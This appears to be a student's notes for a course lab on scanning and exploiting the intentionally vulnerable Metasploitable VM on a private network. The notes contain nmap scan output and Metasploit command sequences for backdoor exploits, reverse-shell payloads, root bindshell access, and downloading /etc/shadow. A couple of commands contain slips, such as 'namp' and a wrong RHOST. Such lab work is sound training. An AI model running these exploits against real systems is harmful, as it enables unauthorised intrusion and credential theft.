Lab 5 - Exploiting Metasploitable
Lab 5 - Exploitation

This lab will take you through the process of scanning for vulnerabilities then exploiting listening services. Most of it will be using tools such as nmap and metasploit.

Lab 5 Submission
During one of the meterpreter sessions where you have root, run the following command:

meterpreter > download /etc/shadow
Upload the shadow file to Gradescope

>>
- Start by getting and understanding of our network
    - Perform an nmap scan of the 10.10.0.0 network
        - no name resolution
        - no port scanning, only host discovery
        >> nmap -n -sn 10.10.0.0/24
        >> two hosts found

    - Perform another scan of only the online hosts
        - no name resolution
        - skip host probing
        - os detection
        - version scanning
        - default ports
        >> sudo nmap -n -Pn -O -sV 10.10.0.10,20
        >> 
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind     2 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp  open  exec        netkit-rsh rexecd
513/tcp  open  login?
514/tcp  open  shell       Netkit rshd
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  bindshell   Metasploitable root shell
2049/tcp open  nfs         2-4 (RPC #100003)
2121/tcp open  ftp         ProFTPD 1.3.1
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp open  vnc         VNC (protocol 3.3)
6000/tcp open  X11         (access denied)
6667/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  unknown

- Do a full scan of Metasploitable
    - Make sure it includes
        - Version Scanning
        - Script Scanning
        - All TCP Ports
        >> sudo namp -n -sV 10.10.0.20 -p- -T4
        >>
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Postfix smtpd
53/tcp    open  domain      ISC BIND 9.4.2
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp   open  rpcbind     2 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp   open  exec        netkit-rsh rexecd
513/tcp   open  login?
514/tcp   open  shell       Netkit rshd
1099/tcp  open  java-rmi    GNU Classpath grmiregistry
1524/tcp  open  bindshell   Metasploitable root shell
2049/tcp  open  nfs         2-4 (RPC #100003)
2121/tcp  open  ftp         ProFTPD 1.3.1
3306/tcp  open  mysql       MySQL 5.0.51a-3ubuntu5
3632/tcp  open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
5432/tcp  open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp  open  vnc         VNC (protocol 3.3)
6000/tcp  open  X11         (access denied)
6667/tcp  open  irc         UnrealIRCd
6697/tcp  open  irc         UnrealIRCd
8009/tcp  open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp  open  unknown
8787/tcp  open  drb         Ruby DRb RMI (Ruby 1.8; path /usr/lib/ruby/1.8/drb)
33838/tcp open  status      1 (RPC #100024)
39056/tcp open  nlockmgr    1-4 (RPC #100021)
41494/tcp open  mountd      1-3 (RPC #100005)
47863/tcp open  java-rmi    GNU Classpath grmiregistry

- Do another scan
    - UDP Scan
    - Only do the top 100
        - Linux sends ICMP unreachable at one per second
        - No need to take that long
    - Include version scanning
    >> sudo nmap -n -sU -sV 10.10.0.20 --top-ports 100
    >>
PORT     STATE         SERVICE     VERSION
53/udp   open          domain      ISC BIND 9.4.2
69/udp   open|filtered tftp
111/udp  open          rpcbind     2 (RPC #100000)
137/udp  open          netbios-ns  Microsoft Windows netbios-ns (workgroup: WORKGROUP)
138/udp  open|filtered netbios-dgm
2049/udp open          nfs         2-4 (RPC #100003)

- Port 1524 tcp open shell Metasploitable root shell
    - nc 10.10.0.20 1524
- Port 512 tcp open exec netkit-rsh rexecd
- Port 513 tcp open login? 
- Port 514 tcp open shell Netkit rshd
    - rlogin -l root 10.10.0.20
- Port 21 tcp open ftp vsftpd 2.3.4
    - msf > search vsftpd
    - msf > use exploit/unix/ftp/vsftpd_234_backdoor
    - msf > set RHOST 10.10.0.20
    - msf > exploit
- Port 6667 tcp open irc Unreal ircd
    - msf > search type:exploit name: irc unreal
    - msf > use exploit/unix/irc/unreal_ircd_3201_backdoor
    - msf > set PAYLOAD cmd/unix/reverse
    - msf > show options
    - msf > set LHOST 10.10.0.10
    - msf > set RHOST 10.10.0.20
    - msf > exploit
- Port 5900 tcp open vnc VNC (protocol 3.3)
    - msf > search type:auxiliary vnc
    - msf > use auxiliary/scanner/vnc/vnc_login
    - msf > set RHOST 10.10.0.10
    - msf > run
- Port 111 tcp open rpcbind 2 (RPC #100000)
    - msf > search nfs
    - msf > use auxiliary/scanner/nfs/nfsmount
    - msf > show options
    - msf > set RHOSTS 10.10.0.20
    - msf > run
- Port 1099 tcp open rmiregistry GNU classpath 
    - msf > search type:exploit platform:linux name:rmi
    - msf > use exploit/multi/misc/java_rmi_server
    - msf > show payloads
    - msf > set payload java/meterpreter/reverse_tcp
    - msf > show options
    - msf > set RHOSTS 10.10.0.20
    - msf > set LHOST 10.10.0.10
    